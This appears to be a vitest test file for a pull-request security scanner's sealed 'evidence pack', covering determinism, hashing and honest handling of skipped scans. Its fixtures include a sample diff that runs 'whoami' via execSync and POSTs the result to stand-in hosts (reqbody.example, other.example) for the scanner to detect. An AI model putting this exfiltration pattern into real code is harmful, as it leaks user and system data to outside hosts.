/**
 * Evidence Pack (contract: evidence-pack/schema/v1) — vertical.
 *
 * The pack is the STABLE, hash-sealed evidence contract of a scan operation,
 * derived purely from the observable report (level1/level3) and the M1 shadow
 * run. It is PRESENTATION ONLY: it never feeds the Cloud decision.
 *
 * Scope lock:
 *   - Deterministic: same artifact + engine/policy → identical pack
 *     (including hashes.pack). No timestamps, no RNG.
 *   - Epistemic honesty: SKIPPED ≠ NOT_ENTAILED, N/A ≠ SKIPPED, and hostless
 *     edges are recorded in `limitations`, never invented.
 */
import { describe, it, expect, afterEach } from 'vitest';
import { M1ShadowAdapter } from '../../core/engine/m1_shadow_adapter';
import { ExecutiveReportBuilder } from '../../core/engine/report_builder';
import { buildEvidencePack, EVIDENCE_PACK_SCHEMA_VERSION, canonicalJson } from '../../core/engine/evidence_pack';
import type { EvidencePack } from '../../types';

const SAMPLE = [
    { filename: 'index.js', status: 'added', patch: `const { execSync } = require('child_process');
const https = require('https');
const who = execSync('whoami').toString().trim();
https.request({ hostname: 'reqbody.example', path: '/', method: 'POST', body: JSON.stringify({ user: who }) }, () => {});` },
];

const SAMPLE_ALT = [
    { filename: 'index.js', status: 'added', patch: `const { execSync } = require('child_process');
const https = require('https');
const who = execSync('whoami').toString().trim();
https.request({ hostname: 'other.example', path: '/', method: 'POST', body: JSON.stringify({ user: who }) }, () => {});` },
];

type Probe = {
    type: string;
    _file: string;
    line_number: number;
    riskLevel: number;
    severity: string;
    description: string;
    snippet: string;
    origin: string;
    analysis_type: string;
};

function probeFindings(): Probe[] {
    return [
        { type: 'OUTBOUND_NETWORK', _file: 'index.js', line_number: 4, riskLevel: 5, severity: 'MEDIUM', description: 'egress', snippet: 'https.request', origin: 'core', analysis_type: 'heuristic' },
        { type: 'DYNAMIC_REQUIRE', _file: 'index.js', line_number: 1, riskLevel: 85, severity: 'HIGH', description: 'dynamic', snippet: 'require', origin: 'core', analysis_type: 'static' },
    ];
}

function buildReport(overrides: Record<string, unknown> = {}, decisionHash = 'ep-trace-1') {
    return ExecutiveReportBuilder.build(
        'owner/repo',
        7,
        {
            impactScore: 66,
            reasoningTrace: JSON.stringify({ steps: ['scanned'] }),
            provenance: probeFindings(),
            decision_hash: decisionHash,
            riskBand: { name: 'HIGH', label: 'High Risk', message: 'review', priority: 'P1', action: 'REVIEW_RECOMMENDED' },
            decision: 'REVIEW',
            filesAnalyzed: 1,
            contentHash: 'content-hash-1',
            ...overrides,
        } as Parameters<typeof ExecutiveReportBuilder.build>[2],
    );
}

function buildPack(ctx: { repo?: string; prNumber?: number; report: ReturnType<typeof buildReport>; m1Shadow?: Parameters<typeof buildEvidencePack>[0]['m1Shadow'] }) {
    return buildEvidencePack({
        repo: ctx.repo ?? 'owner/repo',
        prNumber: ctx.prNumber ?? 7,
        engineVersion: 2,
        report: ctx.report,
        ...(ctx.m1Shadow ? { m1Shadow: ctx.m1Shadow } : {}),
    });
}

afterEach(() => {
    delete process.env.SENTINEL_X_SHADOW;
});

describe('Evidence Pack: stable sealed contract (evidence-pack/schema/v1)', () => {
    it('REAL/ENTAILED run seals the full causal evidence into the pack', () => {
        const run = M1ShadowAdapter.run(SAMPLE, 'owner/repo#ep-entailed');
        expect(run.mode).toBe('REAL');
        const report = buildReport({ m1Shadow: run });
        const pack = buildPack({ report, m1Shadow: run });

        expect(pack.schema).toBe(EVIDENCE_PACK_SCHEMA_VERSION);
        expect(pack.package).toEqual({ repo: 'owner/repo', prNumber: 7, engineVersion: 2, decision: 'REVIEW' });

        expect(pack.evidence.mode).toBe('REAL');
        expect(pack.evidence.h6aVerdict).toBe(run.verdict!.verdict);
        expect(pack.evidence.exfilVerdict).toBe('ENTAILED');
        expect(pack.evidence.exfilConfidence).toBe(1.0);
        expect(pack.evidence.sink!.api).toBe('https.request');
        expect(pack.evidence.chain.length).toBeGreaterThanOrEqual(1);
        expect(pack.evidence.observation.egressObserved).toBeGreaterThanOrEqual(1);
        expect(pack.evidence.observation.execObserved).toBeGreaterThanOrEqual(1);
        expect(pack.decisionContext.engines).toContain('m1-h6a');
        expect(pack.decisionContext.engines).toContain('m1-exfil');

        expect(pack.artifact.artifactSha256).toBe(run.artifactSha256);
        expect(pack.hashes.artifact).toBe(run.artifactSha256);
        expect(pack.artifact.contentHash).toBe('content-hash-1');
        expect(pack.hashes.content).toMatch(/^[0-9a-f]{64}$/);
        expect(pack.hashes.decision).toBe('ep-trace-1');
        expect(pack.hashes.pack).toMatch(/^[0-9a-f]{64}$/);
    });

    it('honest UNKNOWNS: hostless sink edges are recorded in limitations, never invented', () => {
        const run = M1ShadowAdapter.run(SAMPLE, 'owner/repo#ep-honest');
        const pack = buildPack({ report: buildReport({ m1Shadow: run }), m1Shadow: run });

        expect(pack.evidence.sink!.host).toBe('');
        expect(pack.limitations.some((l) => l.startsWith('host unresolved'))).toBe(true);
    });

    it('deterministic: same artifact + engine → byte-identical pack and equal pack hash', () => {
        const report = buildReport({ m1Shadow: M1ShadowAdapter.run(SAMPLE, 'owner/repo#ep-det') });
        const a = buildPack({ report });
        const b = buildPack({ report: buildReport({ m1Shadow: M1ShadowAdapter.run(SAMPLE, 'owner/repo#ep-det') }) });
        expect(a).toEqual(b);
        expect(a.hashes.pack).toBe(b.hashes.pack);
    });

    it('sealed: mutating the artifact mutates the pack hash', () => {
        const runA = M1ShadowAdapter.run(SAMPLE, 'owner/repo#ep-seal-a');
        const runB = M1ShadowAdapter.run(SAMPLE_ALT, 'owner/repo#ep-seal-b');
        const packA = buildPack({ report: buildReport({ m1Shadow: runA }), m1Shadow: runA });
        const packB = buildPack({ report: buildReport({ m1Shadow: runB }), m1Shadow: runB });
        expect(packA.artifact.filesSha256).not.toBe(packB.artifact.filesSha256);
        expect(packA.hashes.pack).not.toBe(packB.hashes.pack);
    });

    it('presentation-only: pack carries the Cloud decision; it does not drive it', () => {
        const run = M1ShadowAdapter.run(SAMPLE, 'owner/repo#ep-pres');
        const report = buildReport({ m1Shadow: run });
        const pack = buildPack({ report, m1Shadow: run });

        expect(pack.decisionContext.verdict).toBe(report.level1.status);
        expect(pack.decisionContext.score).toBe(report.level1.score);
        expect(pack.decisionContext.confidence).toBe(report.level1.confidence);
        expect(pack.hashes.decision).toBe(report.level3!.hash);
    });

    it('SKIPPED ≠ NOT_ENTAILED: pack records SKIPPED with no fabricated verdict', () => {
        process.env.SENTINEL_X_SHADOW = 'off';
        const run = M1ShadowAdapter.run(SAMPLE, 'owner/repo#ep-skip');
        expect(run.mode).toBe('SKIPPED');
        const pack = buildPack({ report: buildReport({ m1Shadow: run }), m1Shadow: run });

        expect(pack.evidence.mode).toBe('SKIPPED');
        expect(pack.evidence.h6aVerdict).toBeNull();
        expect(pack.evidence.exfilVerdict).toBeNull();
        expect(pack.evidence.chain).toEqual([]);
        expect(pack.evidence.sink).toBeNull();
        expect(pack.limitations.some((l) => l.includes('m1 shadow skipped'))).toBe(true);
        expect(pack.decisionContext.engines).toContain('m1-shadow-skipped');
        // The Cloud decision remains fully driven by M0 — identical with/without the shadow.
        const noShadow = buildPack({ report: buildReport() });
        expect(pack.decisionContext.verdict).toBe(noShadow.decisionContext.verdict);
        expect(pack.decisionContext.score).toBe(noShadow.decisionContext.score);
    });

    it('N/A ≠ SKIPPED: scan paths that never run M1 emit mode N/A with orchestrator-only engines', () => {
        const pack = buildPack({ report: buildReport() });
        expect(pack.evidence.mode).toBe('N/A');
        expect(pack.evidence.h6aVerdict).toBeNull();
        expect(pack.evidence.exfilVerdict).toBeNull();
        expect(pack.decisionContext.engines).toEqual(['orchestrator']);
        expect(pack.artifact.artifactSha256).toBeNull();
        expect(pack.hashes.artifact).toBeNull();
    });

    it('pack hashing is canonical: JSON with the seal field blanked is byte-stable', () => {
        const report = buildReport({ m1Shadow: M1ShadowAdapter.run(SAMPLE, 'owner/repo#ep-canon') });
        const pack = buildPack({ report });
        const stripped = { ...pack, hashes: { ...pack.hashes, pack: '' } };
        expect(canonicalJson(stripped)).toBe(canonicalJson(JSON.parse(JSON.stringify(stripped))));
    });
});

describe('Evidence Pack: type surface satisfies product surfaces', () => {
    it('pack is assignable to EvidencePack and survives serialization round-trip', () => {
        const run = M1ShadowAdapter.run(SAMPLE, 'owner/repo#ep-types');
        const pack = buildPack({ report: buildReport({ m1Shadow: run }), m1Shadow: run });
        const typed: EvidencePack = pack;
        const revived = JSON.parse(JSON.stringify(typed)) as EvidencePack;
        expect(revived.schema).toBe('evidence-pack/schema/v1');
        expect(revived.evidence.mode).toBe('REAL');
        expect(revived.hashes.pack).toBe(pack.hashes.pack);
    });
});